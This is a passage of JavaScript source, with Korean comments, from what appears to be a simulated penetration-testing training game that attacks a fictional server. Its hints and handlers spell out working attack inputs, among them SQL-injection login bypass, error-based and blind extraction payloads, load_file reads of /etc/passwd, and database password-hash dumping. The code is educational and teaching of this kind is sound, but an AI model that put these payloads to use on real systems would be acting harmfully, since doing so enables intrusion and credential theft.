  const weak = ['sneaky', 'toor', 'root123', 'pony123', 'qwerty1', 'letmein', 'admin123', 'dragon'];
  const rootPw = weak[Math.floor(r() * weak.length)];
  return [
    { user: 'admin', hash: '*' + hex(40), clear: 'admin' },            // 약함 → 크랙됨
    { user: 'root', hash: '*' + hex(40), clear: rootPw },              // 약함 → 크랙됨
    { user: 'debian-sys-maint', hash: '*' + hex(40), clear: null },    // 강함 → 미해독(현실적)
  ];
}
// --passwords 출력 블록 문자열(배너 뒤에 붙임). host는 결과 로그 경로용.
function sqlmapPwBlock(accts, host) {
  const cracked = accts.filter(a => a.clear != null);
  let s = '\n[INFO] the back-end DBMS is MySQL\nback-end DBMS: MySQL >= 5.0.12'
    + '\n[INFO] fetching database users password hashes'
    + "\n[INFO] writing hashes to a temporary file '/tmp/sqlmaphashes.txt'"
    + "\n[INFO] using hash method 'mysql_passwd'"
    + '\n[INFO] starting dictionary-based cracking (mysql_passwd)'
    + '\n' + cracked.map(a => `[INFO] cracked password '${a.clear}' for user '${a.user}'`).join('\n')
    + '\n\ndatabase management system users password hashes:\n'
    + accts.map(a => `[*] ${a.user} [1]:\n    password hash: ${a.hash}` + (a.clear != null ? `\n    clear-text password: ${a.clear}` : '')).join('\n')
    + `\n\n[*] fetched data logged to text files under '/root/.local/share/sqlmap/output/${host || 'ubuntu-arena'}'`;
  return s;
}
function execExt(cmd) {
  if (/^[A-Z_]+=\S+\s/.test(cmd)) cmd = cmd.replace(/^[A-Z_]+=\S+\s+/, '');
  // 도메인(www.ubuntu-arena.com / ubuntu-arena.com)은 호스트 ubuntu-arena 로 해석(DNS)
  cmd = cmd.replace(/\b(?:www\.)?ubuntu-arena\.com\b/g, 'ubuntu-arena');
  const out = (s, cls) => tprint(s, cls);
  if (M.mongoMode) {
    const mc = cmd.trim(), mcl = mc.toLowerCase();
    if (mcl === 'quit' || mcl === 'exit') { M.mongoMode = false; out('bye', 'g'); setPrompt(); return; }
    if (mcl === 'show dbs' || mcl === 'show databases') {
      const nd = M.nosqlData;
      if (!nd) { out('not connected', 'e'); return; }
      out(`${nd.dbName.padEnd(12)} 0.000GB\nadmin${' '.repeat(7)} 0.000GB\nconfig${' '.repeat(6)} 0.000GB\nlocal${' '.repeat(7)} 0.000GB`, 'g'); return;
    }
    if (mcl.startsWith('use ')) { M.mongoDb = mc.slice(4).trim(); out(`switched to db ${M.mongoDb}`, 'g'); return; }
    if (mcl === 'show collections' || mcl === 'show tables') {
      const nd = M.nosqlData;
      if (!nd) { out('no collections', 'e'); return; }
      out(nd.collections.join('\n'), 'g'); return;
    }
    if (mcl.includes('db.users.find')) {
      const nd = M.nosqlData;
      if (!nd) { out('[]', 'g'); return; }
      const docs = nd.users.map(u => '{ ' + Object.entries(u).map(([k, v]) => `"${k}": "${v}"`).join(', ') + ' }');
      out(docs.join('\n') + edu('\n\n💡 MongoDB에 인증이 없으면(NoAuth) 누구나 모든 컬렉션을 읽을 수 있어요.\n   대책: --auth 옵션으로 인증 활성화, bindIp를 127.0.0.1로 제한.'), 'g');
      if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      return;
    }
    if (mcl.includes('db.') && mcl.includes('.find')) { out('{ }', 'g'); return; }
    out('uncaught exception: SyntaxError', 'e'); return;
  }
  if (M.ftpMode) {
    const fc = cmd.trim().toLowerCase(), fa = cmd.trim().slice(fc.split(/\s/)[0].length).trim();
    if (fc === 'quit' || fc === 'bye' || fc === 'exit') { M.ftpMode = false; M.ftpCwd = null; out('221 Goodbye.', 'g'); setPrompt(); return; }
    if (fc === 'pwd') { out(`257 "${M.ftpCwd || '/'}" is current directory`, 'g'); return; }
    if (fc.startsWith('ls') || fc === 'dir') {
      const cwd = M.ftpCwd || '/';
      const node = resolve(cwd);
      if (!node || node.t !== 'd') { out('550 Failed to open directory.', 'e'); return; }
      const entries = Object.entries(node.children).map(([n, v]) => {
        const isDir = v.t === 'd';
        const perm = isDir ? 'drwxr-xr-x' : '-rw-r--r--';
        const size = isDir ? 4096 : (v.content ? v.content.length : 0);
        return `${perm}  ${isDir ? 2 : 1} 1000 1000 ${String(size).padStart(5)} ${n}`;
      });
      out('200 PORT command successful.\n150 Opening ASCII mode data connection.\n' + (entries.length ? entries.join('\n') : '(empty)') + '\n226 Directory send OK.', 'g'); return;
    }
    if (fc.startsWith('cd')) {
      const target = fa || cmd.trim().split(/\s+/)[1] || '';
      if (!target) { out('550 디렉터리를 지정하세요.', 'e'); return; }
      let next;
      if (target === '..') { next = (M.ftpCwd || '/').replace(/\/[^/]+$/, '') || '/'; }
      else if (target === '/') { next = '/'; }
      else if (target.startsWith('/')) { next = target; }
      else { next = (M.ftpCwd || '/').replace(/\/$/, '') + '/' + target; }
      const node = resolve(next);
      if (!node || node.t !== 'd') { out(`550 ${target}: No such directory.`, 'e'); return; }
      M.ftpCwd = next;
      out('250 Directory successfully changed.', 'g'); return;
    }
    if (fc.startsWith('put')) {
      const fname = fa || cmd.trim().split(/\s+/)[1] || '';
      if (!fname) { out('(local-file) 파일명을 입력하세요: put <파일>', 'e'); return; }
      out(`local: ${fname} remote: ${fname}\n200 PORT command successful.\n150 Opening BINARY mode data connection.\n226 Transfer complete.\n${Math.floor(800 + Math.random() * 400)} bytes sent` + edu('\n\n💡 FTP(File Transfer Protocol)는 파일 전송 프로토콜이에요.\n   put 명령으로 로컬 파일을 원격 서버에 업로드합니다.\n   FTP는 평문 전송이라 패킷 캡처에 취약 — 실무에선 SFTP/SCP를 쓰세요.'), 'g');
      M.ftpUploaded = true;
      if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      return;
    }
    if (fc.startsWith('get')) { out('550 Permission denied.', 'e'); return; }
    out('?Invalid command', 'e'); return;
  }
  if (M.smtpMode) {
    const sc = cmd.trim(), scl = sc.toUpperCase();
    if (scl === 'QUIT') { M.smtpMode = false; out('221 2.0.0 Bye', 'g'); setPrompt(); return; }
    if (scl.startsWith('HELO ') || scl.startsWith('EHLO ')) {
      out('250 ubuntu-arena Hello [10.66.0.9]', 'g'); return;
    }
    if (scl.startsWith('VRFY ')) {
      const user = sc.slice(5).trim().replace(/^<|>$/g, '');
      const known = M.smtpUsers || [M.sshUser, 'root', 'www-data'];
      if (known.includes(user)) {
        out(`252 2.0.0 ${user} <${user}@ubuntu-arena>` + edu(`\n\n💡 SMTP VRFY(Verify)는 메일 서버에 사용자 존재 여부를 묻는 명령이에요.\n   252 응답 = 사용자가 존재함 → 사용자 열거(User Enumeration)에 악용!\n   Morris Worm(1988)도 SMTP를 이용해 사용자 목록을 수집했어요.\n   대책: smtpd_helo_restrictions에서 VRFY 비활성화 (disable_vrfy_command=yes).`), 'g');
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
      } else {
        out(`550 5.1.1 <${user}>: Recipient address rejected: User unknown in local recipient table`, 'e');
      }
      return;
    }
    if (scl.startsWith('EXPN ')) {
      out('502 5.5.2 Error: command not recognized', 'e'); return;
    }
    if (scl.startsWith('MAIL') || scl.startsWith('RCPT') || scl.startsWith('DATA')) {
      out('503 5.5.1 Error: not implemented in training environment', 'w'); return;
    }
    if (scl === 'HELP') {
      out('214 2.0.0 Supported commands: HELO EHLO VRFY MAIL RCPT DATA QUIT HELP', 'g'); return;
    }
    out('500 5.5.2 Error: command not recognized', 'e'); return;
  }
  if (M.mysqlMode && M.dbPentest) {
    const DB = M.dbPentest, pivot = DB.mode === 'pivot', mc = cmd.trim(), mcl = mc.toLowerCase().replace(/;\s*$/, '').trim();
    if (mcl === 'quit' || mcl === 'exit' || mcl === '\\q') { M.mysqlMode = false; out('Bye', 'g'); setPrompt(); return; }
    if (mcl === 'show databases' || mcl === 'show schemas') {
      out('+--------------------+\n| Database           |\n' + DB.databases.map(d => '| ' + d.padEnd(18) + ' |').join('\n') + '\n+--------------------+', 'g'); return;
    }
    if (mcl.startsWith('use ')) { M.dbUseShop = mcl.slice(4).trim().replace(/[`'"]/g, '') === 'shop_db'; out('Database changed', 'g'); setPrompt(); return; }
    if (mcl === 'show tables') {
      if (!M.dbUseShop) return out('ERROR 1046 (3D000): No database selected (USE <db> 를 먼저 하세요)', 'e');
      out('+--------------------+\n| Tables_in_shop_db  |\n' + DB.tables.map(t => '| ' + t.padEnd(18) + ' |').join('\n') + '\n+--------------------+', 'g'); return;
    }
    if (mcl.startsWith('desc ') || mcl.startsWith('describe ')) {
      out('+------------+--------------+------+-----+\n| Field      | Type         | Null | Key |\n+------------+--------------+------+-----+\n| id         | int          | NO   | PRI |\n| name       | varchar(40)  | NO   |     |\n| cardtype   | varchar(16)  | YES  |     |\n| cardnumber | varchar(20)  | YES  |     |\n| expiry     | varchar(5)   | YES  |     |\n+------------+--------------+------+-----+', 'g'); return;
    }
    // mysql.user 해시 덤프
    if (/select\b.*\bfrom\b.*user/.test(mcl) && (mcl.includes('mysql.user') || mcl.includes('password'))) {
      out('+------------+-----------+-------------------------------------------+\n| user       | host      | password                                  |\n+------------+-----------+-------------------------------------------+\n' +
        DB.userHashes.map(u => '| ' + u[0].padEnd(10) + ' | ' + u[1].padEnd(9) + ' | ' + u[2] + ' |').join('\n') +
        '\n+------------+-----------+-------------------------------------------+\n' + DB.userHashes.length + ' rows in set' +
        edu('\n\n💡 mysql.user 테이블에는 DB 계정의 비밀번호 해시가 들어 있어요.\n   host가 %인 root는 "어디서든" 접속 가능 — 외부 노출 시 매우 위험.\n   이 해시들을 파일(db_hash.txt)에 저장한 뒤 john 으로 크랙해 보세요.\n   대책: 외부(%) 접속 host 제한, 강한 비밀번호, 계정 잠금.'), 'g');
      M.dbHashesDumped = true; if (!pivot) redGoal(3); return;
    }
    // 고객/결제 데이터 열람
    if (/select\b/.test(mcl) && /payment|customers|orders|\*/.test(mcl) && !mcl.includes('load_file')) {
      if (!M.dbUseShop) return out('ERROR 1046 (3D000): No database selected (USE shop_db 를 먼저 하세요)', 'e');
      out('+----+--------+----------+-----------------------+--------+\n| id | name   | cardtype | cardnumber            | expiry |\n+----+--------+----------+-----------------------+--------+\n' +
        DB.payment.map(r => '| ' + r[0].padEnd(2) + ' | ' + r[1].padEnd(6) + ' | ' + r[2].padEnd(8) + ' | ' + r[3].padEnd(21) + ' | ' + r[4].padEnd(6) + ' |').join('\n') +
        '\n+----+--------+----------+-----------------------+--------+\n' + DB.payment.length + ' rows in set (훈련용 가짜 데이터)' +
        edu('\n\n💡 결제 정보가 평문/부분마스킹으로 DB에 저장돼 있어요(여기선 전부 가짜).\n   실제라면 카드번호 같은 민감정보는 암호화·토큰화해야 해요(PCI-DSS).\n   대책: 저장 데이터 암호화, 최소 수집, 접근 권한 분리.'), 'g');
      if (!pivot) redGoal(2); return;
    }
    if (mcl.includes('secure_file_priv')) {
      out('+------------------+-------+\n| Variable_name    | Value |\n+------------------+-------+\n| secure_file_priv |       |\n+------------------+-------+\n1 row in set' +
        edu('\n\n💡 secure_file_priv 가 비어 있어요(제한 없음)!\n   root 계정의 FILE 권한 + 빈 secure_file_priv = load_file()로 서버 어디든 읽기.\n   SELECT load_file(\'/etc/passwd\'); 를 시도해 보세요.\n   대책: secure_file_priv 를 특정 폴더로 지정하거나 FILE 권한 제거.'), 'g');
      if (!pivot) redGoal(4); return;
    }
    if (mcl.includes('@@version')) { out('+-------------------------+\n| @@version               |\n+-------------------------+\n| 8.0.33-0ubuntu0.22.04.1 |\n+-------------------------+', 'g'); return; }
    // load_file() — FILE 권한 남용
    const lf = mc.match(/load_file\s*\(\s*['"]([^'"]+)['"]\s*\)/i);
    if (lf) {
      const fp = lf[1];
      if (!pivot && fp === DB.flagPath) {
        out('+-----------------------------------------------------------+\n| load_file(\'' + fp + '\')\n+-----------------------------------------------------------+\n' + DB.flag + '\n+-----------------------------------------------------------+\n1 row in set', 'g');
        M.won = true; winRed(); return;
      }
      if (fp === '/etc/passwd') {
        out('+-----------------------------------------------------------+\n| load_file(\'' + fp + '\')\n+-----------------------------------------------------------+\n' + DB.passwd + '\n+-----------------------------------------------------------+\n1 row in set' +
          (pivot
            ? edu('\n\n💡 DB 권한으로 /etc/passwd 를 읽었어요 — 서버 계정 목록이 노출됐어요.\n   크랙한 DB 비밀번호가 OS 계정 ' + DB.crackUser + ' 에도 재사용돼요(자격증명 재사용).\n   ssh ' + DB.crackUser + '@ubuntu-arena 로 서버에 접속하세요.\n   대책: DB·OS 계정 비밀번호 분리, FILE 권한 제거.')
            : edu('\n\n💡 DB 권한만으로 서버의 /etc/passwd 를 읽었어요!\n   같은 방법으로 목표 파일도 읽을 수 있어요: SELECT load_file(\'' + DB.flagPath + '\');\n   대책: MySQL을 root가 아닌 전용 계정으로 실행, FILE 권한 제거.')), 'g');
        if (pivot) { M.dbCredFound = true; redGoal(1); } else redGoal(4); return;
      }
      if (pivot && (fp === '/root/flag.txt' || fp === '/etc/shadow')) {
        out('+-----------------------+\n| load_file(\'' + fp + '\') |\n+-----------------------+\n| NULL                  |\n+-----------------------+\n(이 DB는 전용 계정으로 실행돼 그 파일을 읽을 수 없어요 — 크랙한 자격증명으로 SSH 접속하세요)', 'w'); return;
      }
      out('+-----------------------+\n| load_file(\'' + fp + '\') |\n+-----------------------+\n| NULL                  |\n+-----------------------+\n(파일이 없거나 읽을 수 없어요)', 'w'); return;
    }
    if (mcl.startsWith('create table') || mcl.startsWith('insert') || mcl.startsWith('create function')) { out('Query OK, 0 rows affected', 'g'); return; }
    if (mcl.startsWith('show ') || mcl.startsWith('select')) { out('Empty set', 'g'); return; }
    out('ERROR 1064 (42000): SQL 구문을 확인하세요 (예: SHOW DATABASES; / SELECT load_file(\'/etc/passwd\');)', 'e'); return;
  }
  const [c0, ...rest] = cmd.split(/\s+/); const arg = rest.join(' '), c = c0.toLowerCase();
  if (rest.includes('--help') || (rest.length === 1 && rest[0] === '-h')) { const h = CMD_HELP[c]; if (h) { out(h, 'g'); return; } }
  addNoise(c, arg); // 소음 기반 탐지: 수상한 행위일수록 추적 시계가 빨리 흐른다
  if (c === 'help') out('정찰    : nmap · masscan · ping · traceroute · whois · dig · hping3 · netdiscover\n열거    : rusers · rpcinfo · enum4linux · showmount · snmpwalk · snmp-check · onesixtyone · ewok · finger · rwho · nbtscan · smtp-user-enum\n브라우저: firefox [URL] · browser  (사이트 둘러보기 + 소스 보기로 단서 찾기)\n웹      : curl · wget · dirb · gobuster · nikto · whatweb · wpscan · sqlmap\n암호    : sslscan · hydra · john · hashcat\n침투    : ssh · ftp · nc · telnet · smbclient · rsh · rlogin · rexec · rshx · crackmapexec\nSMTP    : telnet <대상> 25 → VRFY <사용자>  (SMTP 사용자 열거)\nDB      : mongo · mongosh  (NoSQL 무인증 접속)\nX11     : xwd · xdotool · xev · xspy · convert · feh  (nmap --script=x11-access로 탐지)\n프록시  : burpsuite · intercept on/off · cookie show/set · forward  (HTTP 프록시 쿠키 변조)\n스니핑  : tcpdump · tshark · wireshark  (수동 패킷 캡처·분석)\n프레임워크: msfconsole\n조사    : searchsploit · cat · ls · pwd · whoami · id\n기타    : history · clear · uname · ifconfig · echo · export · apt\n셸      : 파이프 「cmd | grep/head/tail/wc/cut/sort/uniq/tr」 · 변수 「IP=$(명령)」→ $IP · 반복 「for p in 1 2 3; do curl $p; done」\n\n목표: ubuntu-arena 서버를 정찰하고, 취약한 계정을 찾아 SSH로 침투하세요.', 'g');
  else if (c === 'clear') byId('tout').innerHTML = '';
  else if (c === 'whoami') out('kali');
  else if (c === 'id') out('uid=1000(kali) gid=1000(kali) groups=1000(kali),27(sudo)');
  else if (c === 'pwd') out(M.pwd);
  else if (c === 'history') out(M.hist.map((h, i) => ` ${i + 1}  ${h}`).join('\n'));
  else if (c === 'nmap') {
    const scriptM = arg.match(/--script[= ](\S+)/);
    const t = arg.replace(/--script[= ]\S+/g, '').replace(/-p\s*[\d,-]+/g, '').split(/\s+/).filter(x => x && !x.startsWith('-')).pop() || '';
    if (!t) return out('nmap: 대상을 적어주세요 (예: nmap ubuntu-arena)', 'e');
    if (t !== 'ubuntu-arena' && t !== M.targetIP) return out(`nmap: ${t} — 호스트를 찾을 수 없습니다. 대상: ubuntu-arena 또는 ${M.targetIP}`, 'e');
    if (scriptM) {
      if (scriptM[1] === 'x11-access') {
        const hasX11 = M.targetPorts.some(p => p.port === 6000 && p.state === 'open');
        if (hasX11) {
          M.x11Open = true;
          out(`Starting Nmap ( https://nmap.org ) NSE scan of ${t} (${M.targetIP})\nPORT     STATE SERVICE\n6000/tcp open  X11\n\nHost script results:\n|_x11-access: X server access is granted (xhost +)` + edu('\n\n💡 X11(6000/tcp)은 그래픽 디스플레이 서버 프로토콜이에요.\n   xhost+로 접근제한이 해제된 상태 → 원격에서 화면 캡처·키입력 가능!\n   공격 흐름: xwd(캡처) → convert(변환) → feh(보기) | xdotool(키입력)\n   대책: xhost - 로 접근 제한, SSH X forwarding 사용.'), 'g');
        } else {
          out(`Starting Nmap NSE scan of ${t} (${M.targetIP})\nPORT     STATE    SERVICE\n6000/tcp filtered X11` + edu('\n\n💡 X11 서비스가 열려있지 않습니다. 다른 공격 벡터를 시도하세요.'), 'w');
        }
        M.nmapDone = true; redGoal(0);
        return;
      }
      out(`nmap: NSE 스크립트 '${scriptM[1]}' — 훈련 환경 지원 스크립트:\n  x11-access  — X11 서버 인증 확인 (nmap --script=x11-access -p 6000 ubuntu-arena)`, 'e');
      return;
    }
    const hasSV = /-(sV|A)/.test(arg);
    const SVC_VER = {
      21:'vsftpd 3.0.3',22:'OpenSSH 8.9p1 Ubuntu 3ubuntu0.1',
      23:'Linux telnetd',25:'Postfix smtpd',53:'ISC BIND 9.18.12',
      79:'Linux fingerd',80:'Apache httpd 2.4.52 ((Ubuntu))',
      111:'rpcbind 2-4',161:'SNMPv2c',389:'OpenLDAP 2.5.13',
      443:'Apache httpd 2.4.52 (ssl)',445:'Samba smbd 4.15.13',
      2049:'NFS 3-4',3306:'MySQL 8.0.32',5432:'PostgreSQL 14.7',
      6000:'X11 (access: granted)',6379:'Redis key-value store 7.0.8',
      8080:'Apache Tomcat 9.0.71',8443:'Apache httpd 2.4.52 (ssl-alt)',
      27017:'MongoDB 6.0.4'
    };
    const hdr = `Starting Nmap` + (hasSV ? ' version detection' : '') + ` scan of ${t} (${M.targetIP})` + edu(' [Active Scan — 대상에 패킷을 전송합니다]') + `\nPORT      STATE     SERVICE` + (hasSV ? '     VERSION' : '');
    const rows = M.targetPorts.map(p => {
      let line = `${String(p.port).padEnd(5)}/${('tcp').padEnd(4)} ${p.state.padEnd(9)} ${p.svc}`;
      if (hasSV) line += `${' '.repeat(Math.max(1, 10 - p.svc.length))}${SVC_VER[p.port] || p.svc}`;
      return line;
    });
    const portCat = pp => pp <= 1023 ? 'Well-known' : pp <= 49151 ? 'Registered' : 'Dynamic';
    let footer = `\nNmap done: 1 IP address (1 host up) scanned`;
    if (hasSV) footer = `\nService detection performed.` + footer;
    if (M.diff.key === 'hard') footer = `\n\n⚠ IDS/IPS 감지: Snort alert — 포트 스캔 탐지됨 (trace +2)` + footer;
    footer += edu('\n\n💡 포트 분류:\n   Well-known (0~1023): 표준 서비스 (SSH 22, HTTP 80, FTP 21 등). root 권한 필요.\n   Registered (1024~49151): 등록된 애플리케이션 포트 (MySQL 3306, NFS 2049 등).\n   Dynamic (49152~65535): 임시/사설 포트. 클라이언트가 자동 할당.\n   현재 열린 포트: ' + M.targetPorts.filter(p => p.state === 'open').map(p => p.port + '(' + portCat(p.port) + ')').join(', '));
    if (hasSV) footer += edu('\n\n💡 -sV: 서비스 버전 탐지. 배너 그래빙으로 소프트웨어·버전을 식별합니다.\n   searchsploit <서비스 버전>으로 알려진 취약점(CVE)을 검색하세요.');
    out(hdr + '\n' + rows.join('\n') + footer, 'g');
    if (M.diff.key === 'hard') noise(2);
    M.nmapDone = true; redGoal(0);
  }
  else if (c === 'curl') {
    const rawArg = arg;
    const hasData = rawArg.match(/-d\s+"([^"]+)"/) || rawArg.match(/-d\s+'([^']+)'/) || rawArg.match(/-d\s+(\S+)/);
    const url = rawArg.replace(/-d\s+"[^"]*"\s*/g, '').replace(/-d\s+'[^']*'\s*/g, '').replace(/-d\s+\S+\s*/g, '').replace(/-[XH]\s+\S+\s*/g, '').replace(/^['"]|['"]$/g, '').trim();
    if (!url) return out('curl: URL을 적어주세요 (예: curl http://ubuntu-arena/)', 'e');
    // 미끼(decoy) 협력사 포털: SQLi를 시도해도 파라미터화되어 있어 막다른 길(목표 진행 없음)
    if (M.decoys && M.decoys.some(d => d.type === 'decoy_portal') && url.includes('/portal/login') && hasData) {
      out(`HTTP/1.1 401 Unauthorized\nContent-Type: text/html\n\n<h1>로그인 실패</h1><p>아이디 또는 비밀번호가 올바르지 않습니다.</p>` + edu("\n\n💡 이 포털은 Prepared Statement로 파라미터화되어 SQLi가 통하지 않아요(안전).\n   여기는 막다른 길입니다 — 다른 진입점을 찾으세요."), 'w');
      return;
    }
    if (hasData && M.sqliData && M.attackPath === 'sqli_login' && url.includes('/login')) {
      const postBody = hasData[1];
      if (wafBlocked(postBody)) { wafDeny(); return; }
      const sd = M.sqliData;
      const uq = (postBody.match(/user=([^&]*)/) || [])[1] || '';
      const pq = (postBody.match(/pass=([^&]*)/) || [])[1] || '';
      let userInj = uq, passInj = pq;
      try { userInj = decodeURIComponent(uq.replace(/\+/g, ' ')); } catch (e) { userInj = uq.replace(/\+/g, ' '); }
      try { passInj = decodeURIComponent(pq.replace(/\+/g, ' ')); } catch (e) { passInj = pq.replace(/\+/g, ' '); }
      userInj = userInj.replace(/\/\*.*?\*\//g, ''); passInj = passInj.replace(/\/\*.*?\*\//g, '');
      const r = sqlRun(sqlDbLive(), "SELECT id, username, password FROM users WHERE username='" + userInj + "' AND password='" + passInj + "'");
      const res = r.results[0];
      if (res.error === 'extractvalue') {
        const leaked = (res.xpath || '').includes(sd.users[0] ? sd.users[0].password : '\u0000') || sd.users.some(u => (res.xpath || '').includes(u.password));
        out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>XPATH syntax error: '${esc(res.xpath || '')}'</p>` + edu(`\n\n💡 에러 기반(Error-based) SQL Injection — extractvalue/updatexml가 평가한 서브쿼리 값이 XPATH 오류 메시지로 그대로 누출됐어요(앞 ~ 표시, 최대 32자).\n   길면 substring((SELECT …),1,30) 으로 창을 밀며 읽으세요.`), 'g');
        if (leaked) { M.sqliDone = true; if (!M.enumDone) { M.enumDone = true; redGoal(1); } }
        return;
      }
      if (res.error) {
        out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near '${esc(res.near || '')}' at line 1</p>` + edu("\n\n💡 구문 오류가 났어요 — 주입 지점은 맞습니다. 따옴표를 닫고 뒤를 주석 처리하세요.\n   예) user=' OR 1=1 -- &pass=x"), 'w');
        return;
      }
      if ((res.rows || []).length > 0) {
        const who = res.rows[0].username || 'admin';
        out(`HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>로그인 성공!</h1>\n<p>환영합니다, ${esc(String(who))}</p>\n<pre>── ${sd.dbName} 사용자 테이블 ──\n${sd.cols.join(' | ')}\n${'─'.repeat(50)}\n${sd.users.map(u => sd.cols.map(col => u[col]).join(' | ')).join('\n')}\n</pre>` + edu(`\n\n💡 SQL Injection 인증 우회 — WHERE username='' OR 1=1 -- ' AND password='…'\n   OR 1=1은 항상 참 → 행이 반환됨 → 첫 사용자로 로그인, -- 로 비밀번호 검증을 주석 처리.\n   대책: Prepared Statement(매개변수 바인딩), WAF, 입력 검증.`), 'g');
        M.sqliDone = true;
        if (!M.enumDone) { M.enumDone = true; redGoal(1); }
        return;
      }
      out(`HTTP/1.1 401 Unauthorized\n\n<h1>로그인 실패</h1><p>사용자 이름 또는 비밀번호가 올바르지 않습니다.</p>` + edu('\n\n💡 인증 실패(쿼리는 정상 실행, 일치 행 없음). WHERE 조건을 항상 참으로 만드세요:\n   curl -d "user=\' OR 1=1 -- &pass=x" http://ubuntu-arena/login\n   (따옴표로 문자열을 닫고 · OR 1=1 · 뒤는 -- 로 주석)'), 'w');
      return;
    }
    if (M.blindSqliData && M.attackPath === 'blind_sqli' && /[?&]id=/i.test(url)) {
      const bsd = M.blindSqliData;
      const secret = ((bsd.users.find(u => u.username === M.sshUser) || {}).password) || M.sshPw;
      if (!M.blindExtract) M.blindExtract = { target: 'password', len: null, chars: [], done: false };
      const E = M.blindExtract;
      const imgs = ['derpy.png', 'cat.png', 'flag.png'];
      let inj = (url.match(/[?&]id=([^&]*)/i) || [])[1] || '';
      try { inj = decodeURIComponent(inj.replace(/\+/g, ' ')); } catch (e) { inj = inj.replace(/\+/g, ' ').replace(/%27/gi, "'").replace(/%20/gi, ' '); }
      const afterRaw = inj.replace(/^\s*\d+/, '');
      if (afterRaw.trim() && wafBlocked(afterRaw)) { wafDeny(); return; }
      const injClean = inj.replace(/\/\*.*?\*\//g, '');
      const baseId = parseInt((inj.match(/^\s*(\d+)/) || [])[1] || '0');
      const r = sqlRun(sqlDbLive(), 'SELECT title, image FROM gallery WHERE id=' + injClean);
      const res = r.results[0];
      const normalRow = () => { const img = imgs[(baseId - 1) % imgs.length] || 'derpy.png'; return `HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>갤러리</h1>\n<img src="${img}" alt="${img}"><p>id=${baseId || 1} · 이미지: ${img}</p>`; };
      const emptyRow = () => `HTTP/1.1 200 OK\nContent-Type: text/html\n\n<h1>갤러리</h1>\n<p class="empty">조회 결과 없음 (0 rows)</p>`;
      const progress = () => { const shownLen = E.len != null ? E.len : E.chars.length; if (!shownLen && E.len == null) return ''; let shown = ''; for (let i = 0; i < shownLen; i++) shown += (E.chars[i] || '█'); return `\n[추출] 대상=${E.target}  길이=${E.len != null ? E.len : '?'}  값: ${shown || '(미상)'}`; };
      const tryComplete = () => { if (E.done) return false; if (E.len != null && E.len > 0) { let full = ''; for (let i = 0; i < E.len; i++) { if (E.chars[i] == null) return false; full += E.chars[i]; } if (full === secret) { E.done = true; E.full = full; return true; } } return false; };
      const revealBlind = () => { out(`\n[+] 추출 완료 — users.${E.target}: ${E.full}\n[+] 복원된 자격증명: ${M.sshUser} / ${E.full}` + edu("\n\n💡 Blind SQL Injection 으로 비밀번호를 한 글자씩 복원했어요.\n   ssh " + M.sshUser + "@ubuntu-arena 로 접속하세요.\n   대책: Prepared Statement(매개변수 바인딩), 서버측 입력 검증, DB 에러 메시지 억제."), 'g'); M.blindSqliStage = 4; if (!M.enumDone) { M.enumDone = true; redGoal(1); } };
      const fillFromTruth = (hit) => {
        if (!hit) return;
        const tgtName = /passw/i.test(injClean) ? 'password' : /user\s*name|\busername\b/i.test(injClean) ? 'username' : /@@version|version\s*\(/i.test(injClean) ? 'version' : (E.target || 'password');
        let m;
        if ((m = injClean.match(/(?:substring|substr|mid)\s*\([^,]*,\s*(\d+)\s*,\s*1\s*\)\s*=\s*(?:'([^']?)'|char\s*\(\s*(\d+)\s*\)|0x([0-9a-f]{2}))/i))) { const pos = +m[1]; const ch = m[2] != null ? m[2] : m[3] != null ? String.fromCharCode(+m[3]) : m[4] != null ? String.fromCharCode(parseInt(m[4], 16)) : ''; E.target = tgtName; E.chars[pos - 1] = ch; }
        else if ((m = injClean.match(/ascii\s*\(\s*(?:substring|substr|mid)\s*\([^,]*,\s*(\d+)\s*,\s*1\s*\)\s*\)\s*=\s*(\d+)/i))) { const pos = +m[1]; E.target = tgtName; E.chars[pos - 1] = String.fromCharCode(+m[2]); }
        else if ((m = injClean.match(/(?:char_length|length|len)\s*\([^)]*\)\s*=\s*(\d+)/i))) { E.target = tgtName; E.len = +m[1]; }
      };
      const render = () => {
        if (!M) return;
        if (res.error) {
          if (res.error === 'extractvalue') {
            const got = res.xpath || '';
            const leaked = bsd.users.some(u => got.includes(u.password)) || got.includes(secret);
            out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>XPATH syntax error: '${esc(got)}'</p>` + edu(`\n\n💡 에러 기반(Error-based) SQLi — extractvalue(1,concat(0x7e,(SELECT password FROM users LIMIT 0,1))) 의 서브쿼리 값이 오류 메시지로 누출됐어요(앞 ~, 최대 32자).\n   길면 substring((SELECT password FROM users LIMIT 0,1),1,30) 으로 창을 밀며 읽으세요.`), 'g');
            if (leaked) { E.done = true; E.full = secret; M.blindSqliStage = 4; if (!M.enumDone) { M.enumDone = true; redGoal(1); } }
            else if (M.blindSqliStage < 2) M.blindSqliStage = 2;
            return;
          }
          if (res.error === 'union') out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>The used SELECT statements have a different number of columns</p>` + edu(`\n\n💡 UNION 컬럼 수가 원본 쿼리(2개: title,image)와 안 맞아요. ORDER BY n-- - 로 컬럼 수를 먼저 확인하세요.`), 'w');
          else if (res.error === 'order') out(`HTTP/1.1 500 Internal Server Error\nContent-Type: text/html\n\n<h1>Database error</h1>\n<p>Unknown column '${res.badOrder}' in 'order clause'</p>` + edu(`\n\n💡 ORDER BY ${res.badOrder} 오류 → 컬럼은 ${res.badOrder - 1}개예요(title,image).`), 'w');
          else if (res.error === 'notable') out(`HTTP/1.1 500 Internal Server Error\n\n<h1>Database error</h1>\n<p>Table doesn't exist: ${esc(res.noTable || '')}</p>`, 'w');
